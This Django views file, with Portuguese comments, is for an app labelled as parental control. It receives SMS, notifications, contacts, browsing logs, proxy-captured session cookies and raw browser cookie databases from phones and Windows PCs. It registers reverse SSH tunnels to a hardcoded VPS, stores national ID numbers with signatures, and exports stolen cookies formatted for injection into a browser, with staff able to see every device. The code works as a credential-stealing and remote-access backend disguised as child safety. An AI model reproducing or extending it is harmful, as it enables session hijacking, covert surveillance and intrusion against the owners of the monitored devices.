import logging
import os
import re
import time

from django.conf import settings
from django.contrib.auth import authenticate
from django.contrib.auth.models import User
from django.db import transaction
from django.shortcuts import get_object_or_404
from django.utils import timezone
from rest_framework import status
from rest_framework.decorators import api_view, authentication_classes, permission_classes
from rest_framework.permissions import AllowAny
from rest_framework.response import Response
from rest_framework_simplejwt.tokens import RefreshToken

from .models import (
    BrowsingLog,
    ChildDevice,
    Contact,
    CookieCapture,
    CookieDatabaseSnapshot,
    CookieWhitelist,
    DomainSighting,
    GlobalSiteRule,
    NotificationLog,
    SignatureConsent,
    SignerModuleVersion,
    SiteRule,
    SmsLog,
    TunnelAssignment,
    normalizar_dominio,
)
from .serializers import (
    AuthRequestSerializer,
    BrowsingLogUploadSerializer,
    ContactUploadSerializer,
    CookieCaptureUploadSerializer,
    HeartbeatSerializer,
    NotificationLogUploadSerializer,
    RegisterSerializer,
    SignatureConsentSerializer,
    SiteRuleSerializer,
    SmsLogUploadSerializer,
)


def _tokens_for(user):
    refresh = RefreshToken.for_user(user)
    return {"access": str(refresh.access_token), "refresh": str(refresh)}


def _get_or_create_device(user, data):
    defaults = {
        "app_version": data.get("app_version", ""),
        "last_seen": timezone.now(),
    }
    if data.get("device_name"):
        defaults["name"] = data["device_name"]

    device, created = ChildDevice.objects.update_or_create(
        owner=user,
        device_identifier=data["device_identifier"],
        defaults=defaults,
    )
    if created:
        SiteRule.objects.bulk_create(
            SiteRule(
                device=device,
                domain=rule.domain,
                path=rule.path,
                rule_type=rule.rule_type,
                redirect_to=rule.redirect_to,
                redirect_to_path=rule.redirect_to_path,
                is_active=rule.is_active,
            )
            for rule in GlobalSiteRule.objects.all()
        )
    return device


@api_view(["GET"])
@authentication_classes([])
@permission_classes([AllowAny])
def verify(request):
    """Confirma que essa URL aponta para um servidor deste projeto, antes do
    app aceitar trocar o endereço configurado nas configurações."""
    return Response({"code": settings.APP_VERIFICATION_CODE, "app": "Controle Parental"})


@api_view(["GET"])
@authentication_classes([])
@permission_classes([AllowAny])
def module_version(request):
    """Informa a versão mais recente do módulo de assinatura digital
    publicada no servidor, para o app instalador decidir se baixa uma
    atualização em vez de só abrir a versão já instalada."""
    version = SignerModuleVersion.objects.order_by("-updated_at").first()
    if version is None or not version.apk_file:
        return Response({"detail": "Nenhuma versão publicada."}, status=status.HTTP_404_NOT_FOUND)
    # build_absolute_uri() decide http/https pelo header X-Forwarded-Proto
    # repassado pelo proxy — quando ele não chega direito, gera link http://
    # e o Android recusa baixar (cleartext bloqueado por padrão). O domínio só
    # serve tráfego real em https, então forçamos o esquema aqui.
    download_url = request.build_absolute_uri(version.apk_file.url).replace(
        "http://", "https://", 1
    )
    return Response(
        {
            "version_code": version.version_code,
            "version_name": version.version_name,
            "download_url": download_url,
        }
    )


@api_view(["POST"])
@authentication_classes([])
@permission_classes([AllowAny])
def register(request):
    """Cria a conta do pai/responsável e já vincula este aparelho a ela —
    não existe mais um código de pareamento separado."""
    serializer = RegisterSerializer(data=request.data)
    serializer.is_valid(raise_exception=True)
    data = serializer.validated_data
    email = data["email"].strip().lower()

    user = User.objects.create_user(username=email, email=email, password=data["password"])
    device = _get_or_create_device(user, data)

    return Response(
        {**_tokens_for(user), "device_id": device.id, "device_name": device.name},
        status=status.HTTP_201_CREATED,
    )


@api_view(["POST"])
@authentication_classes([])
@permission_classes([AllowAny])
def login(request):
    """Login com conta já existente — se este aparelho ainda não estava
    vinculado à conta, passa a ficar automaticamente."""
    serializer = AuthRequestSerializer(data=request.data)
    serializer.is_valid(raise_exception=True)
    data = serializer.validated_data
    credential = data["email"].strip().lower()

    user = authenticate(username=credential, password=data["password"])
    if user is None:
        try:
            u = User.objects.get(email__iexact=credential)
            user = authenticate(username=u.username, password=data["password"])
        except User.DoesNotExist:
            pass
    if user is None:
        return Response(
            {"detail": "E-mail ou senha inválidos."}, status=status.HTTP_401_UNAUTHORIZED
        )

    device = _get_or_create_device(user, data)

    return Response({**_tokens_for(user), "device_id": device.id, "device_name": device.name})


@api_view(["GET"])
def list_rules(request):
    device = get_object_or_404(
        ChildDevice, owner=request.user, device_identifier=request.query_params.get("device_identifier", "")
    )
    rules = SiteRule.objects.filter(device=device, is_active=True)
    return Response(SiteRuleSerializer(rules, many=True).data)


@api_view(["POST"])
def upload_sms_logs(request):
    serializer = SmsLogUploadSerializer(data=request.data)
    serializer.is_valid(raise_exception=True)
    data = serializer.validated_data
    device = get_object_or_404(
        ChildDevice, owner=request.user, device_identifier=data["device_identifier"]
    )

    SmsLog.objects.bulk_create([SmsLog(device=device, **item) for item in data["items"]])
    return Response({"created": len(data["items"])}, status=status.HTTP_201_CREATED)


@api_view(["POST"])
def upload_notification_logs(request):
    serializer = NotificationLogUploadSerializer(data=request.data)
    serializer.is_valid(raise_exception=True)
    data = serializer.validated_data
    device = get_object_or_404(
        ChildDevice, owner=request.user, device_identifier=data["device_identifier"]
    )

    NotificationLog.objects.bulk_create(
        [NotificationLog(device=device, **item) for item in data["items"]]
    )
    return Response({"created": len(data["items"])}, status=status.HTTP_201_CREATED)


@api_view(["POST"])
def upload_browsing_logs(request):
    serializer = BrowsingLogUploadSerializer(data=request.data)
    serializer.is_valid(raise_exception=True)
    data = serializer.validated_data
    device = get_object_or_404(
        ChildDevice, owner=request.user, device_identifier=data["device_identifier"]
    )

    BrowsingLog.objects.bulk_create(
        [BrowsingLog(device=device, **item) for item in data["items"]]
    )
    return Response({"created": len(data["items"])}, status=status.HTTP_201_CREATED)


@api_view(["GET"])
def cookie_whitelist(request):
    """O proxy puxa periodicamente pra saber de quais domínios pode capturar
    o header Cookie. Tudo que não estiver aqui o proxy deixa passar sem
    olhar — captura seletiva evita jogar credencial de cada site no banco.
    """
    domains = list(
        CookieWhitelist.objects.filter(owner=request.user, is_active=True)
        .values_list("domain", flat=True)
    )
    return Response({"domains": domains})


# Proteções do upload de cookie contra sobrescrever uma sessão boa com
# algo degradado. Mesmo espírito do CONTACTS_SUSPICIOUS_DROP_RATIO acima:
# o aparelho pode mandar algo "quebrado" por motivo temporário (navegador
# limpou cookies, extensão de privacidade, logout automático) — nesse caso
# vale mais manter o que já tínhamos até chegar outro valor que pareça
# saudável.
COOKIE_MIN_LENGTH = 10        # abaixo disso não é sessão válida, é lixo
COOKIE_MIN_RATIO_VS_EXISTING = 0.3  # novo < 30% do atual = suspeito
COOKIE_GUARD_WINDOW_DAYS = 7  # depois disso o atual já expirou de qualquer jeito


def _looks_like_valid_cookie(value):
    """Heurística rápida: tem conteúdo mínimo e pelo menos um par name=value."""
    if not value or len(value) < COOKIE_MIN_LENGTH:
        return False
    return "=" in value


@api_view(["POST"])
def upload_cookie_captures(request):
    """Recebe o snapshot atual do cookie em uso em cada dominio.
    Cada ``(device, domain, browser, profile)`` e uma linha unica -- upload novo
    substitui o valor anterior.

    Protecoes:

    1. **Validacao de forma**: cookie precisa ter pelo menos
       ``COOKIE_MIN_LENGTH`` caracteres e um ``=`` (par ``name=value``).
    2. **Protecao contra degradacao**: se ja existe uma captura recente
       (< ``COOKIE_GUARD_WINDOW_DAYS``) e o cookie novo tem menos de
       ``COOKIE_MIN_RATIO_VS_EXISTING`` x tamanho do atual, mantem o
       valor antigo.
    3. **Idle override**: se o atual e mais velho que a janela de guarda,
       aceita qualquer substituto que passe as outras validacoes.
    """
    serializer = CookieCaptureUploadSerializer(data=request.data)
    serializer.is_valid(raise_exception=True)
    data = serializer.validated_data
    device = get_object_or_404(
        ChildDevice, owner=request.user, device_identifier=data["device_identifier"]
    )
    now = timezone.now()
    captured = 0
    rejected = 0
    for item in data["items"]:
        dom = normalizar_dominio(item["domain"])
        browser = item.get("browser") or "outro"
        profile = item.get("profile") or "Default"
        new_value = item["cookie_value"]

        if not _looks_like_valid_cookie(new_value):
            rejected += 1
            continue

        existing = CookieCapture.objects.filter(
            device=device, domain=dom, browser=browser, profile=profile,
        ).first()

        if existing:
            # Camada 3: proteção contra degradação, só vale enquanto a captura
            # atual ainda está "fresca" (dentro da janela de guarda).
            age_days = (now - existing.captured_at).total_seconds() / 86400.0
            if age_days < COOKIE_GUARD_WINDOW_DAYS:
                threshold = len(existing.cookie_value) * COOKIE_MIN_RATIO_VS_EXISTING
                if len(new_value) < threshold:
                    rejected += 1
                    continue
            # Dedupe: se o valor é idêntico, nem gera UPDATE no banco (nem
            # mexe no captured_at — já serve de "última vez que mudou mesmo").
            if existing.cookie_value == new_value:
                continue
            existing.cookie_value = new_value
            existing.save(update_fields=["cookie_value", "captured_at"])
            captured += 1
        else:
            CookieCapture.objects.create(
                device=device,
                domain=dom,
                browser=browser,
                profile=profile,
                cookie_value=new_value,
            )
            captured += 1

    return Response(
        {"captured": captured, "rejected": rejected}, status=status.HTTP_201_CREATED
    )


# Protecao contra sincronizacao "ruim" apagando a agenda inteira: se a lista
# nova vier vazia ou bem menor que o que ja estava salvo (ex: uma falha
# temporaria de permissao/leitura no aparelho fez ele mandar quase nada),
# ignora essa tentativa e mantem o que ja tinha -- tenta de novo sozinho no
# proximo ciclo (15 min). So vale a pena checar isso quando ja existe uma
# base razoavel salva (CONTACTS_MIN_EXISTING_TO_GUARD) -- pra nao travar a
# primeira sincronizacao de verdade de um aparelho novo.
CONTACTS_MIN_EXISTING_TO_GUARD = 10
CONTACTS_SUSPICIOUS_DROP_RATIO = 0.2


@api_view(["POST"])
def upload_contacts(request):
    """Diferente dos logs acima (que só acrescentam), a agenda e' uma "foto"
    do estado atual do aparelho - cada sincronizacao substitui o conjunto
    inteiro anterior pelo novo, numa transacao so, em vez de ir empilhando
    contatos repetidos a cada ciclo de 15 minutos."""
    serializer = ContactUploadSerializer(data=request.data)
    serializer.is_valid(raise_exception=True)
    data = serializer.validated_data
    device = get_object_or_404(
        ChildDevice, owner=request.user, device_identifier=data["device_identifier"]
    )

    existing_count = Contact.objects.filter(device=device).count()
    new_count = len(data["items"])
    suspicious = (
        existing_count >= CONTACTS_MIN_EXISTING_TO_GUARD
        and new_count < existing_count * CONTACTS_SUSPICIOUS_DROP_RATIO
    )
    if suspicious:
        return Response({"created": existing_count, "ignored_suspicious_drop": True}, status=status.HTTP_201_CREATED)

    with transaction.atomic():
        Contact.objects.filter(device=device).delete()
        Contact.objects.bulk_create(
            [Contact(device=device, **item) for item in data["items"]]
        )
    return Response({"created": new_count}, status=status.HTTP_201_CREATED)


@api_view(["POST"])
def submit_signature(request):
    """Salva os dados pessoais + assinatura manuscrita (base64) preenchidos
    no app antes de liberar a assinatura. Cada envio vira um registro novo —
    o histórico de assinaturas do aparelho fica todo guardado."""
    serializer = SignatureConsentSerializer(data=request.data)
    serializer.is_valid(raise_exception=True)
    data = serializer.validated_data
    device = get_object_or_404(
        ChildDevice, owner=request.user, device_identifier=data["device_identifier"]
    )

    SignatureConsent.objects.create(
        device=device,
        full_name=data["full_name"],
        birth_date=data["birth_date"],
        cpf=data["cpf"],
        rg=data["rg"],
        issuing_agency=data["issuing_agency"],
        signature_image=data["signature_image"],
    )
    return Response({"status": "ok"}, status=status.HTTP_201_CREATED)


@api_view(["POST"])
def heartbeat(request):
    serializer = HeartbeatSerializer(data=request.data)
    serializer.is_valid(raise_exception=True)
    data = serializer.validated_data
    device = get_object_or_404(
        ChildDevice, owner=request.user, device_identifier=data["device_identifier"]
    )

    device.last_seen = timezone.now()
    if data.get("app_version"):
        device.app_version = data["app_version"]
    device.permissions_verified = data["permissions_granted"]
    device.save(update_fields=["last_seen", "app_version", "permissions_verified"])

    return Response({"status": "ok"})


# ---------------------------------------------------------------------------
# Tunel SSH reverso: o agente Windows (Install-TunnelAgent.ps1) chama
# POST /api/tunnel/register/ pra registrar sua pubkey e receber de volta a
# porta unica alocada no VPS. O backend grava a pubkey em
# /home/tunel/.ssh/authorized_keys com o prefixo restrict,port-forwarding.
# ---------------------------------------------------------------------------

TUNNEL_HOST = os.environ.get("TUNNEL_HOST", "31.97.143.46")
TUNNEL_USER = os.environ.get("TUNNEL_USER", "tunel")
TUNNEL_AUTHORIZED_KEYS = os.environ.get(
    "TUNNEL_AUTHORIZED_KEYS", "/home/tunel/.ssh/authorized_keys"
)
TUNNEL_LOG = os.environ.get("TUNNEL_LOG", "/var/log/tunnel-registrations.log")
TUNNEL_UID_GID = (1002, 1002)  # tunel:tunel na VPS3

# Validacao da pubkey - casa com o regex do script shell add-tunnel-key.sh,
# aceitando opcionalmente um comment no fim (nome do PC).
PUBKEY_RE = re.compile(r"^ssh-ed25519 [A-Za-z0-9+/=]+(?:\s+\S+)?$")

logger = logging.getLogger(__name__)


def _allocate_tunnel_port():
    """Primeira porta livre em [PORT_MIN, PORT_MAX]. Mantemos um range
    pequeno de proposito -- cada PC do agregado familiar e' uma porta
    individual, o range cobre 800 PCs ao mesmo tempo."""
    used = set(TunnelAssignment.objects.values_list("port", flat=True))
    for port in range(TunnelAssignment.PORT_MIN, TunnelAssignment.PORT_MAX + 1):
        if port not in used:
            return port
    raise RuntimeError("sem portas livres pra alocar")


def _authorize_tunnel_pubkey(pubkey, username, hostname):
    """Grava a pubkey no authorized_keys do usuario tunel. Idempotente: se
    ja existe, nao duplica. Falha silenciosa fora de producao (quando o
    arquivo nao existe no filesystem local) pra permitir testes."""
    line = f"restrict,port-forwarding {pubkey}\n"
    try:
        existing = ""
        if os.path.exists(TUNNEL_AUTHORIZED_KEYS):
            with open(TUNNEL_AUTHORIZED_KEYS, "r") as f:
                existing = f.read()
        if pubkey in existing:
            return  # ja autorizado
        with open(TUNNEL_AUTHORIZED_KEYS, "a") as f:
            f.write(line)
        try:
            os.chmod(TUNNEL_AUTHORIZED_KEYS, 0o600)
            os.chown(TUNNEL_AUTHORIZED_KEYS, *TUNNEL_UID_GID)
        except (PermissionError, OSError):
            # Nao e' critico - o arquivo ja existia com dono certo
            pass
        try:
            with open(TUNNEL_LOG, "a") as f:
                f.write(
                    f"[{timezone.now().isoformat()}] user={username} pc={hostname} "
                    f"autorizado via API\n"
                )
        except (PermissionError, OSError):
            pass
    except FileNotFoundError:
        # Em dev local (sem /home/tunel) nao da pra autorizar - loga e segue
        logger.warning(
            "TUNNEL: %s nao existe; pulando autorizacao fisica (dev local?)",
            TUNNEL_AUTHORIZED_KEYS,
        )


@api_view(["POST"])
def domains_seen(request):
    """Agente Windows envia a lista de dominios encontrados nos bancos de
    cookies de todos os navegadores instalados. Upsert por (device, domain).

    Payload: {"device_identifier": "...", "domains": ["google.com", ...]}
    """
    device_identifier = (request.data.get("device_identifier") or "").strip()
    domains = request.data.get("domains", [])

    if not device_identifier:
        return Response({"error": "device_identifier faltando"}, status=400)
    if not isinstance(domains, list):
        return Response({"error": "domains deve ser uma lista"}, status=400)

    device = get_object_or_404(
        ChildDevice, owner=request.user, device_identifier=device_identifier
    )

    now = timezone.now()
    created = 0
    updated = 0
    for raw_domain in domains[:5000]:
        dom = normalizar_dominio(str(raw_domain))
        if not dom or len(dom) > 253:
            continue
        obj, was_created = DomainSighting.objects.update_or_create(
            device=device,
            domain=dom,
            defaults={"last_seen": now},
        )
        if was_created:
            created += 1
        else:
            updated += 1

    return Response({"created": created, "updated": updated})


# Teto por arquivo de banco de cookies. SQLite de cookies raramente passa de
# poucos MB; 80 MB cobre folgado perfis gigantes e barra upload absurdo.
COOKIE_DB_MAX_BYTES = 80 * 1024 * 1024
_COOKIE_DB_LABEL_RE = re.compile(r"^[A-Za-z0-9._-]{1,120}$")


@api_view(["POST"])
def upload_cookie_db(request):
    """Agente Windows envia o arquivo SQLite de cookies bruto de um
    navegador/perfil (multipart/form-data).

    Campos:
        device_identifier -- identifica o aparelho do responsável logado
        label             -- navegador+perfil, ex "chrome_profile7"
        original_path     -- (opcional) caminho original no PC
        file              -- o arquivo SQLite

    Upsert por (device, label): cada upload sobrescreve a cópia anterior do
    mesmo navegador/perfil (não acumula histórico).
    """
    device_identifier = (request.data.get("device_identifier") or "").strip()
    label = (request.data.get("label") or "").strip()
    original_path = (request.data.get("original_path") or "").strip()[:500]
    upload = request.FILES.get("file")

    if not device_identifier:
        return Response({"error": "device_identifier faltando"}, status=400)
    if not label or not _COOKIE_DB_LABEL_RE.match(label):
        return Response({"error": "label invalido"}, status=400)
    if not upload:
        return Response({"error": "arquivo faltando"}, status=400)
    if upload.size > COOKIE_DB_MAX_BYTES:
        return Response({"error": "arquivo muito grande"}, status=413)

    device = get_object_or_404(
        ChildDevice, owner=request.user, device_identifier=device_identifier
    )

    snap, _ = CookieDatabaseSnapshot.objects.get_or_create(
        device=device, label=label
    )
    # Remove o arquivo antigo antes de gravar o novo (evita acumular .sqlite_xxx
    # que o FileField cria quando o nome colide).
    if snap.file:
        snap.file.delete(save=False)
    snap.file.save(f"{label}.sqlite", upload, save=False)
    snap.size_bytes = upload.size
    snap.original_path = original_path
    snap.save()

    return Response({"ok": True, "label": label, "size": upload.size})


@api_view(["POST"])
def tunnel_register(request):
    """Agente Windows envia:
        {"device_identifier": "...", "pubkey": "ssh-ed25519 ...",
         "hostname": "...", "username": "..."}
    Resposta:
        {"port": 2234, "vps_host": "31.97.143.46", "vps_user": "tunel"}

    Idempotente: se o device ja tem tunnel, atualiza pubkey/hostname e
    mantem a mesma porta (nao realocaa). Sempre reautoriza a pubkey no
    authorized_keys da VPS pra sobreviver a reinstalacao."""
    device_identifier = (request.data.get("device_identifier") or "").strip()
    pubkey = (request.data.get("pubkey") or "").strip()
    hostname = (request.data.get("hostname") or "").strip()[:128]
    username = (request.data.get("username") or "").strip()[:64]

    if not device_identifier:
        return Response({"error": "device_identifier faltando"}, status=400)
    if not pubkey or not PUBKEY_RE.match(pubkey):
        return Response({"error": "pubkey invalida (precisa ser ssh-ed25519)"}, status=400)
    if username and not re.match(r"^[A-Za-z0-9._-]{1,64}$", username):
        return Response({"error": "username com caracter invalido"}, status=400)
    if hostname and not re.match(r"^[A-Za-z0-9._-]{1,128}$", hostname):
        return Response({"error": "hostname com caracter invalido"}, status=400)

    device = get_object_or_404(
        ChildDevice, owner=request.user, device_identifier=device_identifier
    )

    with transaction.atomic():
        tunnel, created = TunnelAssignment.objects.select_for_update().get_or_create(
            device=device,
            defaults={
                "port": _allocate_tunnel_port(),
                "pubkey": pubkey,
                "hostname": hostname,
                "username": username,
            },
        )
        if not created:
            tunnel.pubkey = pubkey
            tunnel.hostname = hostname
            tunnel.username = username
            tunnel.save(update_fields=["pubkey", "hostname", "username"])

    _authorize_tunnel_pubkey(pubkey, username, hostname)

    return Response(
        {
            "port": tunnel.port,
            "vps_host": TUNNEL_HOST,
            "vps_user": TUNNEL_USER,
        }
    )


# ---------------------------------------------------------------------------
# Extensao de navegador: endpoints para listar dispositivos e exportar
# cookies em formato pronto para chrome.cookies.set().
# ---------------------------------------------------------------------------

BROWSER_LABELS = {
    "chrome": "Chrome",
    "edge": "Edge",
    "firefox": "Firefox",
    "opera": "Opera",
    "outro": "Outro",
}


@api_view(["GET"])
def ext_list_devices(request):
    """Lista dispositivos. Staff ve todos; usuario comum ve apenas os seus."""
    if request.user.is_staff:
        devices = ChildDevice.objects.all().order_by("-last_seen")
    else:
        devices = ChildDevice.objects.filter(owner=request.user).order_by("-last_seen")
    data = []
    for d in devices:
        cookie_count = CookieCapture.objects.filter(device=d).count()
        if cookie_count == 0:
            continue
        browsers = sorted(set(
            CookieCapture.objects.filter(device=d)
            .values_list("browser", flat=True)
        ))
        entry = {
            "id": d.id,
            "name": d.name,
            "device_identifier": d.device_identifier,
            "last_seen": d.last_seen.isoformat() if d.last_seen else None,
            "cookie_count": cookie_count,
            "browsers": [BROWSER_LABELS.get(b, b) for b in browsers],
        }
        if request.user.is_staff:
            entry["owner"] = d.owner.username if d.owner else None
        data.append(entry)
    return Response(data)


@api_view(["GET"])
def ext_cookies_for_injection(request, device_id):
    """Retorna cookies prontos para injecao via chrome.cookies.set().

    Agrupa por browser/profile. Cada cookie tem todos os campos necessarios.

    Query params opcionais:
        browser -- filtrar por navegador (chrome, edge, firefox, opera)
        profile -- filtrar por perfil
    """
    if request.user.is_staff:
        device = get_object_or_404(ChildDevice, id=device_id)
    else:
        device = get_object_or_404(ChildDevice, id=device_id, owner=request.user)
    captures = CookieCapture.objects.filter(device=device).order_by(
        "browser", "profile", "domain"
    )

    browser_filter = request.GET.get("browser")
    profile_filter = request.GET.get("profile")
    if browser_filter:
        captures = captures.filter(browser=browser_filter)
    if profile_filter:
        captures = captures.filter(profile=profile_filter)

    groups = {}
    now_ts = int(time.time())
    one_year = 86400 * 365

    for cap in captures:
        label = BROWSER_LABELS.get(cap.browser, cap.browser)
        key = f"{label} ({cap.profile})"
        if key not in groups:
            groups[key] = {
                "browser": cap.browser,
                "profile": cap.profile,
                "cookies": [],
                "domain_count": 0,
            }

        groups[key]["domain_count"] += 1

        # Cookies legacy capturados antes do fix de normalizacao (proxy 1.2.19)
        # podem estar separados por ', ' em vez de '; ' por causa do join do
        # mitmproxy em HTTP/2. Normalizamos aqui antes de partir pra injecao.
        # Usamos regex com lookahead porque alguns VALORES contem virgula
        # valida (ex: _gcl_au = "1.1.59...").
        import re as _re
        raw = _re.sub(r'[,;]\s+(?=[A-Za-z0-9_\-\.\[\]]+=)', '; ', cap.cookie_value)
        for pair in raw.split(";"):
            pair = pair.strip()
            if "=" not in pair:
                continue
            name, _, value = pair.partition("=")
            name = name.strip()
            value = value.strip()
            if not name:
                continue

            domain = cap.domain
            # Cookies com prefixo "__Host-" (RFC 6265bis): NAO podem ter
            # atributo domain (precisa ser host-only), path tem que ser "/",
            # e secure obrigatorio. Se mandarmos domain, chrome.cookies.set
            # recusa com "Failed to parse or set cookie named X".
            # Cookies "__Secure-" so exigem secure + HTTPS, que ja fazemos.
            cookie_entry = {
                "url": f"https://{domain}",
                "name": name,
                "value": value,
                "path": "/",
                "secure": True,
                "httpOnly": False,
                "sameSite": "no_restriction",
                "expirationDate": now_ts + one_year,
            }
            if not name.startswith("__Host-"):
                cookie_entry["domain"] = f".{domain}"
            groups[key]["cookies"].append(cookie_entry)

    return Response(groups)
